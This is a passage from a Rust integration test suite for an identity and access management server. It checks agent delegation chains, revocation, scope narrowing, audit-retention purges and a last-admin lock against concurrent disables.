            roles: contract.who.roles.clone(),
            self_resource: false,
            owner: contract.who.owner,
            members: contract.who.members,
        },
    };
    let generated = aioverload_iam::policy_gen::generate(&[route_contract])?;
    let policies = Arc::new(PolicyStore::new());
    policies.reload(&generated.schema, &generated.policies)?;

    let audit = Arc::new(RecordingAudit::default());
    let guard = Arc::new(
        CommandGuard::new(
            CommandRegistry::new(vec![contract])?,
            Arc::new(ApiProofVerifier {
                verifier: api.verifier.clone(),
            }),
            Arc::new(HttpDelegationSource {
                base: api.base.clone(),
                token: admin.token.clone(),
            }),
            Arc::new(CedarCommandAuthorizer {
                inner: aioverload_iam::authorizer::Authorizer::new(policies),
            }),
            audit.clone(),
            Arc::new(InMemoryStore::default()),
            "harness-test",
        )
        .with_owners(Some(owners)),
    );
    let filter = SubjectFilter::new("harness.v0.session.*.cmd.>")?;
    let serving = guard.clone();
    let serving_bus = bus.clone();
    let serve_task = tokio::spawn(async move {
        serving
            .serve(
                &serving_bus,
                &filter,
                "harness-owner-gate",
                |request: CommandRequest<MessageCommand>| async move {
                    Ok(MessageResponse {
                        executed_by: request.principal.id,
                    })
                },
            )
            .await
    });
    // A fresh envelope per send: the command id is the idempotence key.
    let envelope = || {
        EventEnvelope::new(
            "bridge-test",
            MessageCommand {
                content: "hello".to_string(),
            },
        )
    };

    let subject_one = command_subject(
        "harness",
        Version::V0,
        "session",
        session_one.to_string(),
        "message",
    )?;

    // Absence of chain: the plain agent token mints a proof (iam's own guard
    // lets it — the chain rule is the consumer's), and the owner gate refuses
    // it: an agent always acts through a delegation.
    let plain_minter = ApiProofMinter {
        base: api.base.clone(),
        token: plain_token,
    };
    let denied = request_command_retry::<_, MessageResponse, _>(
        &bus,
        &subject_one,
        &envelope(),
        &plain_minter,
    )
    .await;
    let reason = denied
        .expect_err("a chainless agent proof is refused")
        .to_string();
    assert!(
        reason.contains("an agent always acts through a delegation"),
        "the denial names the missing chain: {reason}"
    );

    // The chained proof passes: the chain verifies against iam's fresh
    // introspection, the decision substitutes the delegator, and the owner
    // arm names her — the handler sees the delegator, never the agent.
    let chained_minter = ApiProofMinter {
        base: api.base.clone(),
        token: chained_token.clone(),
    };
    let response: MessageResponse =
        request_command_retry(&bus, &subject_one, &envelope(), &chained_minter).await?;
    assert_eq!(
        response.executed_by, ada.principal_id,
        "the handler sees the delegator, never the agent"
    );

    // The owner arm itself bites: the same valid chain on a session owned by
    // someone else is denied.
    let subject_two = command_subject(
        "harness",
        Version::V0,
        "session",
        session_two.to_string(),
        "message",
    )?;
    let denied = request_command_retry::<_, MessageResponse, _>(
        &bus,
        &subject_two,
        &envelope(),
        &chained_minter,
    )
    .await;
    let reason = denied
        .expect_err("a foreign-owned session refuses the chain")
        .to_string();
    assert!(
        reason.contains("no policy permits"),
        "the owner clause is the denying arm: {reason}"
    );

    // A proof minted while the delegation is live, for one exact envelope.
    let inflight = envelope();
    let inflight_hash = sha256_hex(&serde_json::to_vec(&inflight)?);
    let (status, body) = mint_proof(
        &api,
        &agent_client(&chained_token)?,
        &json!({
            "subject": subject_one.to_string(),
            "payload_hash": inflight_hash,
        }),
    )
    .await?;
    assert_eq!(status, 200, "the live delegation mints: {body}");
    let inflight_minter = StaticMinter {
        proof: body["proof"].as_str().expect("the proof").to_string(),
    };

    // Revoke the delegation through the real route. Two cuts, both honest:
    // the in-flight proof (minted pre-revoke, within its sixty seconds) is
    // refused by the consumer guard on its fresh introspection...
    let (status, _) = revoke(&api, &api.client(&ada), delegation_id).await?;
    assert_eq!(status, 200);
    let denied = request_command_retry::<_, MessageResponse, _>(
        &bus,
        &subject_one,
        &inflight,
        &inflight_minter,
    )
    .await;
    let reason = denied.expect_err("a revoked chain is refused").to_string();
    assert!(
        reason.contains("the delegation was revoked"),
        "the denial names the revocation: {reason}"
    );

    // ...and no new proof can be minted at all: iam's own guard refuses the
    // mint on the same freshness path, before anything reaches the bus.
    let denied = request_command_retry::<_, MessageResponse, _>(
        &bus,
        &subject_one,
        &envelope(),
        &chained_minter,
    )
    .await;
    let reason = denied
        .expect_err("the proof mint itself is refused")
        .to_string();
    assert!(
        reason.contains("could not be minted"),
        "the mint is refused upstream: {reason}"
    );

    // The decisions were audited with the real attribution: the allow names
    // the agent as principal, the delegator as actor, the delegation record;
    // the denials name their reasons.
    let events = audit.events();
    assert!(
        events.iter().any(|event| {
            event.kind == CommandAuditKind::Allow
                && event.principal_id == Some(agent_id)
                && event.actor_id == Some(ada.principal_id)
                && event.delegation_id == Some(delegation_id)
        }),
        "the chained allow is audited with the real attribution: {events:?}"
    );
    assert!(
        events.iter().any(|event| {
            event.kind == CommandAuditKind::Deny
                && event
                    .reason
                    .contains("an agent always acts through a delegation")
        }),
        "the chainless denial is audited: {events:?}"
    );
    assert!(
        events.iter().any(|event| {
            event.kind == CommandAuditKind::Deny && event.reason.contains("revoked")
        }),
        "the revoked denial is audited: {events:?}"
    );

    serve_task.abort();
    Ok(())
}

/// A12 (ADR-0027 §7): the audit retention is off by default, purges only
/// rows past the one-year floor in bounded batches when enabled, and
/// never changes a decision — a delegation introspection and a guarded
/// owner call behave identically before and after the purge, and the
/// audit read keeps serving the remaining trail.
#[tokio::test]
async fn the_audit_retention_never_changes_a_decision() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-retention",
        "pw-ada-retention",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (_agent_token, delegation_id) =
        mint_delegation(&api, &ada, "ada-retention-agent", &["events.sandbox"]).await?;
    let mallory = create_user(&api, &admin, "mallory-retention", "pw-mallory", &[], &[]).await?;
    let path = format!("{}/v0/delegations/{delegation_id}", api.base);

    // the guarded owner call and the third-principal denial, before the
    // purge
    let response = api.client(&ada).get(&path).send().await?;
    assert_eq!(response.status(), 200, "the delegator reads the delegation");
    let before: Value = response.json().await?;
    let response = api.client(&mallory).get(&path).send().await?;
    assert_eq!(response.status(), 403, "a third principal is denied");

    // the trail so far, then every row backdated past the floor — plus
    // one fresh audited call, so exactly one recent row exists
    let pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    let total: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM audit_events")
        .fetch_one(&pool)
        .await?;
    assert!(total >= 5, "the scenario audited itself: {total}");
    sqlx::query("UPDATE audit_events SET occurred_at = occurred_at - interval '400 days'")
        .execute(&pool)
        .await?;
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?limit=1", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the fresh audited call");

    let store = aioverload_iam_server::db::Store::new(
        aioverload_iam_server::db::connect(&api.db_url).await?,
    );

    // the default config: nothing deletes, even 400 days out
    let deleted = aioverload_iam_server::audit_retention::purge_batch(
        &store,
        &aioverload_iam_server::state::AuditRetentionConfig::default(),
        chrono::Utc::now(),
    )
    .await?;
    assert_eq!(deleted, 0, "the disabled default purges nothing");
    let remaining: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM audit_events")
        .fetch_one(&pool)
        .await?;
    assert_eq!(remaining, total + 1, "every row survives the default");

    // enabled: bounded batches, only the rows past the floor
    let config = aioverload_iam_server::state::AuditRetentionConfig {
        enabled: true,
        max_age_days: 365,
        batch_size: 2,
        interval_secs: 3_600,
    };
    let first =
        aioverload_iam_server::audit_retention::purge_batch(&store, &config, chrono::Utc::now())
            .await?;
    assert_eq!(first, 2, "the batch is bounded");
    let second =
        aioverload_iam_server::audit_retention::purge_batch(&store, &config, chrono::Utc::now())
            .await?;
    assert_eq!(second, 2, "the next batch is bounded too");
    let mut purged = first + second;
    loop {
        let batch = aioverload_iam_server::audit_retention::purge_batch(
            &store,
            &config,
            chrono::Utc::now(),
        )
        .await?;
        purged += batch;
        if batch == 0 {
            break;
        }
    }
    assert_eq!(purged, total as u64, "only the 400-day-old rows purged");
    let remaining: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM audit_events")
        .fetch_one(&pool)
        .await?;
    assert_eq!(remaining, 1, "the fresh row stays");

    // the decisions are unchanged: the owner call and the denial behave
    // identically after the purge
    let response = api.client(&ada).get(&path).send().await?;
    assert_eq!(response.status(), 200, "the owner call still succeeds");
    let after: Value = response.json().await?;
    assert_eq!(
        before, after,
        "the introspection is byte-identical across the purge"
    );
    let response = api.client(&mallory).get(&path).send().await?;
    assert_eq!(response.status(), 403, "the denial is unchanged");

    // the audit read still serves the remaining trail — every entry is
    // recent, and the post-purge denial is on it
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?limit=100", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        200,
        "the audit read works after the purge"
    );
    let page: Value = response.json().await?;
    let entries = page["entries"].as_array().expect("entries");
    let cutoff = chrono::Utc::now() - chrono::Duration::days(1);
    for entry in entries {
        let occurred_at: chrono::DateTime<chrono::Utc> = entry["occurred_at"]
            .as_str()
            .expect("the timestamp")
            .parse()?;
        assert!(
            occurred_at > cutoff,
            "only the fresh rows remain: {occurred_at}"
        );
    }
    assert!(
        entries
            .iter()
            .any(|entry| entry["kind"] == "deny" && entry["action"] == "iam.delegation.read"),
        "the post-purge denial is on the trail: {entries:?}"
    );
    Ok(())
}

/// The retention floor of ADR-0027 §7 holds even when the purge is
/// enabled: `max_age_days` below 365 fails the boot validation, and a
/// non-positive batch fails too.
#[test]
fn the_audit_retention_floor_is_one_year() {
    let mut config = Config::default();
    config
        .validate()
        .expect("the default config validates (the purge is off)");
    config.audit_retention.max_age_days = 364;
    let error = config.validate().unwrap_err().to_string();
    assert!(
        error.contains("audit_retention.max_age_days"),
        "the floor names itself: {error}"
    );
    config.audit_retention.max_age_days = 365;
    config.validate().expect("the floor validates");
    config.audit_retention.batch_size = 0;
    let error = config.validate().unwrap_err().to_string();
    assert!(error.contains("batch_size"), "{error}");
}

// ---------------------------------------------------------------------------
// F3: post-creation scope grant/revoke, the delegation-scope intersection,
// and the disable critical section.
// ---------------------------------------------------------------------------

/// Calls the scope assignment route as the given caller; the status and body.
async fn assign_scopes(
    api: &Api,
    caller: &reqwest::Client,
    principal_id: Uuid,
    grant: &[&str],
    revoke: &[&str],
) -> TestResult<(u16, Value)> {
    let response = caller
        .post(format!("{}/v0/principals/{principal_id}/scopes", api.base))
        .json(&json!({
            "grant": grant,
            "revoke": revoke,
        }))
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

/// Calls the role assignment route as the given caller; the status and body.
async fn assign_roles(
    api: &Api,
    caller: &reqwest::Client,
    principal_id: Uuid,
    grant: &[&str],
    revoke: &[&str],
) -> TestResult<(u16, Value)> {
    let response = caller
        .post(format!("{}/v0/principals/{principal_id}/roles", api.base))
        .json(&json!({
            "grant": grant,
            "revoke": revoke,
        }))
        .send()
        .await?;
    Ok((response.status().as_u16(), response.json().await?))
}

/// The F3 grant/revoke matrix: org-admin only (the Cedar role arm denies
/// and audits a non-admin), the fresh post-write answer, audited grants and
/// revocations, idempotent replays (a held scope re-granted, an absent scope
/// revoked), the unknown-scope rejection and the unknown-principal 404.
#[tokio::test]
async fn scopes_grant_and_revoke_mid_life_with_idempotent_replays() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-scope",
        "pw-ada-scope",
        &["operator"],
        &["events.sandbox"],
    )
    .await?;

    // A non-admin — even on its own principal — is outside the org-admin
    // arm: denied by Cedar, and the denial audited.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&ada),
        ada.principal_id,
        &["events.run"],
        &[],
    )
    .await?;
    assert_eq!(status, 403, "a non-admin cannot assign scopes: {body}");
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.scope.assign"
                && entry["principal_id"].as_str() == Some(ada.principal_id.to_string().as_str())),
        "the non-admin scope attempt is audited: {page}"
    );

    // The admin grants a second scope; the answer is the fresh state and
    // the grant is audited with what was granted.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &["events.run"],
        &[],
    )
    .await?;
    assert_eq!(status, 200, "the grant succeeds: {body}");
    assert_eq!(
        body["scopes"],
        json!(["events.run", "events.sandbox"]),
        "the answer is the fresh post-write state: {body}"
    );
    let page = audit_of_kind(&api, &admin, "allow").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.scope.assign"
                && entry["reason"].as_str().is_some_and(
                    |reason| reason.contains("events.run") && reason.contains("granted")
                )),
        "the scope grant records what was granted: {page}"
    );

    // Re-granting a held scope: a replay no-op, never an error, the same
    // fresh state.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &["events.run"],
        &[],
    )
    .await?;
    assert_eq!(status, 200, "a held scope re-grants as a no-op: {body}");
    assert_eq!(body["scopes"], json!(["events.run", "events.sandbox"]));

    // The admin revokes the first scope; the very next read sees it.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &[],
        &["events.sandbox"],
    )
    .await?;
    assert_eq!(status, 200, "the revocation succeeds: {body}");
    assert_eq!(
        body["scopes"],
        json!(["events.run"]),
        "the revocation takes effect at the very next decision: {body}"
    );
    let page = audit_of_kind(&api, &admin, "revoked").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.scope.assign"
                && entry["reason"].as_str().is_some_and(|reason| reason
                    .contains("events.sandbox")
                    && reason.contains("revoked"))),
        "the scope revocation records what was pulled: {page}"
    );

    // Revoking an absent scope: a replay no-op, never an error.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &[],
        &["events.sandbox"],
    )
    .await?;
    assert_eq!(status, 200, "an absent scope revokes as a no-op: {body}");
    assert_eq!(body["scopes"], json!(["events.run"]));

    // The store agrees with the route's answer — the self-read's fresh
    // scopes are the granted rows after the change.
    let response = api
        .client(&ada)
        .get(format!("{}/v0/principals/{}", api.base, ada.principal_id))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let detail: Value = response.json().await?;
    assert_eq!(detail["scopes"], json!(["events.run"]));

    // An unknown scope is rejected by the foreign key; nothing moves.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &["events.nope"],
        &[],
    )
    .await?;
    assert_eq!(status, 400, "an unknown scope is refused: {body}");
    let (status, body) =
        assign_scopes(&api, &api.client(&admin), ada.principal_id, &[], &[]).await?;
    assert_eq!(status, 200, "the state did not move: {body}");
    assert_eq!(body["scopes"], json!(["events.run"]));

    // An unknown principal is a 404, never an audited change.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        Uuid::now_v7(),
        &["events.run"],
        &[],
    )
    .await?;
    assert_eq!(status, 404, "an unknown principal is refused: {body}");
    Ok(())
}

/// The heart of F3: when a delegator loses a scope, every delegation they
/// minted stops granting it — the introspection narrows (the workitems
/// assignment validation and every consumer guard ride it), the chained
/// exchange renews with the narrowed set, the agent's own principal read
/// narrows, and the NATS credential mint derives subjects from the narrowed
/// set only. Never the widening direction: the untouched scope keeps
/// working everywhere, and a re-grant widens the delegation back.
#[tokio::test]
async fn a_delegator_losing_a_scope_narrows_the_delegation_on_every_face() -> TestResult {
    let (api, admin) = start_api().await?;
    // Ada holds three scopes; the delegation grants two — a strictly
    // smaller subset.
    let ada = create_user(
        &api,
        &admin,
        "ada-narrow",
        "pw-ada-narrow",
        &[],
        &["events.sandbox", "events.audit", "events.run"],
    )
    .await?;
    let (token, delegation_id, agent_id) = mint_delegation_full(
        &api,
        &ada,
        "ada-narrow-agent",
        &["events.sandbox", "events.audit"],
    )
    .await?;
    let client = agent_client(&token)?;
    let introspection_url = format!("{}/v0/delegations/{delegation_id}", api.base);

    // Baseline: the introspection surfaces both granted scopes.
    let response = api.client(&ada).get(&introspection_url).send().await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    let scopes: BTreeSet<String> = body["scopes"]
        .as_array()
        .expect("scopes")
        .iter()
        .map(|scope| scope.as_str().expect("a scope").to_string())
        .collect();
    assert_eq!(
        scopes,
        BTreeSet::from(["events.audit".to_string(), "events.sandbox".to_string()]),
        "the live delegation carries both granted scopes: {body}"
    );

    // Baseline: the agent's NATS mint derives BOTH scopes' subjects.
    let response = client
        .post(format!("{}/v0/nats-credentials", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the agent mints");
    let creds: Value = response.json().await?;
    let claims = aioverload_iam::nats_creds::decode_jwt_claims(
        creds["account_jwt"].as_str().expect("the jwt"),
    )?;
    let subjects: BTreeSet<String> = claims["nats"]["pub"]["allow"]
        .as_array()
        .expect("pub allow")
        .iter()
        .map(|subject| subject.as_str().expect("a subject").to_string())
        .collect();
    assert!(
        subjects.contains("sandbox.v0.>") && subjects.contains("iam.v0.audit.>"),
        "both scopes grant their subjects: {subjects:?}"
    );

    // The cut: the admin revokes events.audit from the delegator through
    // the new route.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &[],
        &["events.audit"],
    )
    .await?;
    assert_eq!(status, 200, "the delegator loses the scope: {body}");

    // The introspection narrows: the delegation now grants only what the
    // delegator still holds.
    let response = api.client(&ada).get(&introspection_url).send().await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(
        body["scopes"],
        json!(["events.sandbox"]),
        "the effective scopes are the delegation's grants narrowed to the delegator's current scopes: {body}"
    );

    // The chained exchange renews with the narrowed set — a fresh token
    // never carries the lost scope.
    let key = create_api_key(&api, &admin, agent_id, "narrow-agent-root").await?;
    let (status, body) = exchange_key(&api, &key, Some(delegation_id)).await?;
    assert_eq!(status, 200, "the chained exchange renews: {body}");
    assert_eq!(
        body["scopes"],
        json!(["events.sandbox"]),
        "the chained token carries the narrowed set: {body}"
    );

    // The agent's own principal read narrows — the fresh record every
    // guard loads.
    let response = client
        .get(format!("{}/v0/principals/{agent_id}", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let detail: Value = response.json().await?;
    assert_eq!(
        detail["scopes"],
        json!(["events.sandbox"]),
        "the agent's scopes are the delegation's effective scopes: {detail}"
    );

    // The NATS mint face narrows: no credential ever carries the lost
    // scope's subjects again.
    let response = client
        .post(format!("{}/v0/nats-credentials", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let creds: Value = response.json().await?;
    let claims = aioverload_iam::nats_creds::decode_jwt_claims(
        creds["account_jwt"].as_str().expect("the jwt"),
    )?;
    let subjects: BTreeSet<String> = claims["nats"]["pub"]["allow"]
        .as_array()
        .expect("pub allow")
        .iter()
        .map(|subject| subject.as_str().expect("a subject").to_string())
        .collect();
    assert!(
        subjects.contains("sandbox.v0.>") && !subjects.contains("iam.v0.audit.>"),
        "the mint derives subjects from the narrowed set only: {subjects:?}"
    );

    // The narrowing is honest, not a revocation: re-granting the scope to
    // the delegator restores the delegation's full grant at the next read.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &["events.audit"],
        &[],
    )
    .await?;
    assert_eq!(status, 200, "the scope returns: {body}");
    let response = api.client(&ada).get(&introspection_url).send().await?;
    assert_eq!(response.status(), 200);
    let body: Value = response.json().await?;
    assert_eq!(
        body["scopes"],
        json!(["events.sandbox", "events.audit"]),
        "the re-grant widens the delegation back — the intersection is a live computation: {body}"
    );
    Ok(())
}

/// The events command guard rides iam's introspection route through its
/// delegation source: when the delegator loses a scope, a proof minted
/// while the delegation still granted it fails the guard's chain check —
/// the proof's scopes exceed the delegation — while a fresh proof carrying
/// the narrowed set still executes. Fail closed on the narrowed set, never
/// a silent widening, and never an over-revocation of the live chain.
#[tokio::test]
async fn a_delegators_lost_scope_fails_the_command_guards_chain_closed() -> TestResult {
    let (api, admin) = start_api_with(|_| (), true, axum::Router::new()).await?;
    // Ada holds three scopes; the delegation grants two.
    let ada = create_user(
        &api,
        &admin,
        "ada-cmd-narrow",
        "pw-ada-cmd-narrow",
        &[],
        &["events.sandbox", "events.audit", "events.run"],
    )
    .await?;
    let (agent_token, _delegation_id, _agent_id) = mint_delegation_full(
        &api,
        &ada,
        "ada-cmd-narrow-agent",
        &["events.sandbox", "events.audit"],
    )
    .await?;

    // The consumer-side guard — the events command guard every NATS command
    // face runs — over the real iam ports and a real NATS.
    let nats_port = api
        ._nats
        .as_ref()
        .expect("the nats container")
        .get_host_port_ipv4(4222)
        .await?;
    let bus = EventBus::connect(format!("nats://127.0.0.1:{nats_port}").as_str()).await?;

    // A session owned by ada: the owner arm lets her (and her chain) act.
    let session = Uuid::now_v7();
    let owners = Arc::new(MapOwners {
        map: Mutex::new(HashMap::new()),
    });
    owners.set(session, vec![ada.principal_id]);

    let contract = session_message_contract();
    let route_contract = aioverload_iam::guard::RouteContract {
        method: "NATS".to_string(),
        path: contract.filter()?.to_string(),
        operation_id: contract.action.clone(),
        action: contract.action.clone(),
        resource: aioverload_iam::guard::ResourceSpec {
            kind: contract.resource_kind.clone(),
            selector: aioverload_iam::guard::ResourceSelector::Literal {
                id: "subject".to_string(),
            },
        },
        access: aioverload_iam::guard::Access::SignedIn,
        who: aioverload_iam::guard::Who {
            roles: contract.who.roles.clone(),
            self_resource: false,
            owner: contract.who.owner,
            members: contract.who.members,
        },
    };
    let generated = aioverload_iam::policy_gen::generate(&[route_contract])?;
    let policies = Arc::new(PolicyStore::new());
    policies.reload(&generated.schema, &generated.policies)?;

    let audit = Arc::new(RecordingAudit::default());
    let guard = Arc::new(
        CommandGuard::new(
            CommandRegistry::new(vec![contract])?,
            Arc::new(ApiProofVerifier {
                verifier: api.verifier.clone(),
            }),
            Arc::new(HttpDelegationSource {
                base: api.base.clone(),
                token: admin.token.clone(),
            }),
            Arc::new(CedarCommandAuthorizer {
                inner: aioverload_iam::authorizer::Authorizer::new(policies),
            }),
            audit.clone(),
            Arc::new(InMemoryStore::default()),
            "harness-test",
        )
        .with_owners(Some(owners)),
    );
    let filter = SubjectFilter::new("harness.v0.session.*.cmd.>")?;
    let serving = guard.clone();
    let serving_bus = bus.clone();
    let serve_task = tokio::spawn(async move {
        serving
            .serve(
                &serving_bus,
                &filter,
                "harness-scope-narrowing",
                |request: CommandRequest<MessageCommand>| async move {
                    Ok(MessageResponse {
                        executed_by: request.principal.id,
                    })
                },
            )
            .await
    });
    let envelope = || {
        EventEnvelope::new(
            "bridge-test",
            MessageCommand {
                content: "hello".to_string(),
            },
        )
    };
    let subject = command_subject(
        "harness",
        Version::V0,
        "session",
        session.to_string(),
        "message",
    )?;

    // Baseline: the chained agent's fresh proof executes — the handler
    // sees the delegator.
    let chained_minter = ApiProofMinter {
        base: api.base.clone(),
        token: agent_token.clone(),
    };
    let response: MessageResponse =
        request_command_retry(&bus, &subject, &envelope(), &chained_minter).await?;
    assert_eq!(
        response.executed_by, ada.principal_id,
        "the chain executes on behalf of the delegator"
    );

    // A proof minted while the delegation still granted both scopes, for
    // one exact envelope — the credential of an in-flight publisher.
    let inflight = envelope();
    let inflight_hash = sha256_hex(&serde_json::to_vec(&inflight)?);
    let (status, body) = mint_proof(
        &api,
        &agent_client(&agent_token)?,
        &json!({
            "subject": subject.to_string(),
            "payload_hash": inflight_hash,
        }),
    )
    .await?;
    assert_eq!(status, 200, "the over-scoped delegation mints: {body}");
    let proof = body["proof"].as_str().expect("the proof").to_string();
    let claims = api.verifier.verify(&proof)?;
    assert_eq!(
        claims.scopes.iter().cloned().collect::<BTreeSet<_>>(),
        BTreeSet::from(["events.sandbox".to_string(), "events.audit".to_string()]),
        "the in-flight proof carries both scopes"
    );
    let inflight_minter = StaticMinter { proof };

    // The cut: the delegator loses events.audit through the new route.
    let (status, body) = assign_scopes(
        &api,
        &api.client(&admin),
        ada.principal_id,
        &[],
        &["events.audit"],
    )
    .await?;
    assert_eq!(status, 200, "the delegator loses the scope: {body}");

    // The in-flight, over-scoped proof fails the guard's chain check on
    // the narrowed introspection — the delegation is still live, but the
    // proof asks for a scope the delegation no longer grants.
    let denied =
        request_command_retry::<_, MessageResponse, _>(&bus, &subject, &inflight, &inflight_minter)
            .await;
    let reason = denied
        .expect_err("an over-scoped proof is refused on the narrowed set")
        .to_string();
    assert!(
        reason.contains("the proof's scopes exceed its delegation"),
        "the denial names the narrowed chain: {reason}"
    );

    // A fresh proof — carrying the narrowed set — still executes: the cut
    // narrowed the delegation, it did not revoke it.
    let response: MessageResponse =
        request_command_retry(&bus, &subject, &envelope(), &chained_minter).await?;
    assert_eq!(
        response.executed_by, ada.principal_id,
        "the narrowed chain still executes within its granted scopes"
    );

    // The denial is on the command guard's own trail, with its reason.
    let events = audit.events();
    assert!(
        events.iter().any(|event| {
            event.kind == CommandAuditKind::Deny
                && event
                    .reason
                    .contains("the proof's scopes exceed its delegation")
        }),
        "the narrowed-chain denial is audited: {events:?}"
    );

    serve_task.abort();
    Ok(())
}

/// The disable critical section (F3, closing the F1+F2 residual window):
/// two org-admins concurrently cutting each other — the last two — can no
/// longer both pass the count. One falls; the other is refused — by the
/// last-admin count when it reaches the critical section, or fail-closed
/// at the guard when its own disable committed first — the refusal is
/// audited naming its rule, and exactly one enabled org-admin remains.
#[tokio::test]
async fn concurrent_last_admin_cuts_serialize_one_falls_one_refuses() -> TestResult {
    let (api, admin) = start_api().await?;
    let deputy = create_user(
        &api,
        &admin,
        "deputy-lock",
        "pw-deputy-lock",
        &["org-admin"],
        &[],
    )
    .await?;

    // The two cuts, fired concurrently: each admin disables the other.
    let admin_cuts_deputy = api
        .client(&admin)
        .post(format!(
            "{}/v0/principals/{}/disable",
            api.base, deputy.principal_id
        ))
        .send();
    let deputy_cuts_admin = api
        .client(&deputy)
        .post(format!(
            "{}/v0/principals/{}/disable",
            api.base, admin.principal_id
        ))
        .send();
    let (res_a, res_b) = tokio::join!(admin_cuts_deputy, deputy_cuts_admin);
    let (res_a, res_b) = (res_a?, res_b?);
    let statuses = [res_a.status().as_u16(), res_b.status().as_u16()];
    let body_a: Value = res_a.json().await?;
    let body_b: Value = res_b.json().await?;
    // Exactly one cut lands (200) — the lock serializes, so never
    // 200+200 and never a 500. The loser meets one of the two documented
    // refusals, depending on where the race catches it: the 409
    // "last enabled org-admin" when it passed the guard while both
    // admins were still enabled and entered the critical section after
    // the winner committed, or the fail-closed 403 "the principal is
    // disabled" when its own disable committed first and the guard
    // denies before the last-admin count is ever evaluated.
    let (refused_status, refused) = match (statuses[0], statuses[1]) {
        (200, other) if other != 200 => (other, &body_b),
        (other, 200) if other != 200 => (other, &body_a),
        _ => {
            return Err(format!("exactly one cut lands: {statuses:?} {body_a} {body_b}").into());
        }
    };
    let reason = refused["error"].as_str().unwrap_or_default();
    match refused_status {
        409 => assert!(
            reason.contains("last enabled org-admin"),
            "the 409 names the last-admin rule: {refused}"
        ),
        403 => assert!(
            reason.contains("the principal is disabled"),
            "the 403 is the fail-closed disabled denial: {refused}"
        ),
        other => {
            return Err(format!("an undocumented refusal answered: {other} {refused}").into());
        }
    }

    // Whichever way the race went: exactly one enabled org-admin stands.
    let store = store_of(&api).await?;
    let admin_row = store
        .principal(admin.principal_id)
        .await?
        .expect("the admin exists");
    let deputy_row = store
        .principal(deputy.principal_id)
        .await?
        .expect("the deputy exists");
    assert_eq!(
        admin_row.disabled as u8 + deputy_row.disabled as u8,
        1,
        "exactly one of the last two admins fell"
    );

    // The refusal is audited as a deny naming ITS rule — the last-admin
    // count or the fail-closed disabled denial — read through the
    // SURVIVOR's token: whichever way the race went, the fallen admin's
    // token dies at its next decision (the disable freshness path), so
    // only the one who still stands can read the trail. Deterministic in
    // either lock order.
    let expected_reason = if refused_status == 409 {
        "last enabled org-admin"
    } else {
        "the principal is disabled"
    };
    let survivor = if admin_row.disabled { &deputy } else { &admin };
    let page = audit_of_kind(&api, survivor, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.principal.disable"
                && entry["reason"]
                    .as_str()
                    .is_some_and(|reason| reason.contains(expected_reason))),
        "the refusal is on the trail naming its rule ({expected_reason}): {page}"
    );
    Ok(())
}

/// The mechanism proof of the critical section, deterministic: while the
/// advisory lock is held by another transaction, a guarded disable cannot
/// proceed; the moment the holder releases (rollback), the disable
/// completes. The serialization the last-admin guard depends on, shown at
/// the store level where it lives.
#[tokio::test]
async fn the_disable_critical_section_holds_until_the_lock_releases() -> TestResult {
    let (api, admin) = start_api().await?;
    let victim = create_user(&api, &admin, "victim-lock", "pw-victim-lock", &[], &[]).await?;
    let store = store_of(&api).await?;

    // Hold the critical section from a second connection: the transaction
    // stays open, so the transaction-scoped lock stays held.
    let holder_pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    let mut holder = holder_pool.begin().await?;
    sqlx::query("SELECT pg_advisory_xact_lock($1)")
        .bind(aioverload_iam_server::db::LAST_ADMIN_LOCK_KEY)
        .execute(&mut *holder)
        .await?;

    // The guarded disable blocks on the section, it cannot complete.
    let disable = tokio::spawn({
        let store = store.clone();
        async move { store.disable_principal_guarded(victim.principal_id).await }
    });
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert!(
        !disable.is_finished(),
        "the disable waits for the critical section"
    );

    // Release (the rollback drops the transaction-scoped lock): the
    // disable completes and the victim falls.
    drop(holder);
    let outcome = tokio::time::timeout(Duration::from_secs(5), disable).await??;
    assert_eq!(
        outcome?,
        aioverload_iam_server::db::GuardedDisable::Disabled,
        "the disable completes once the section releases"
    );
    let row = store
        .principal(victim.principal_id)
        .await?
        .expect("the victim exists");
    assert!(row.disabled, "the victim fell");
    Ok(())
}

// ---------------------------------------------------------------------------
// The last-admin guard on the role-revocation path: revoking org-admin rides
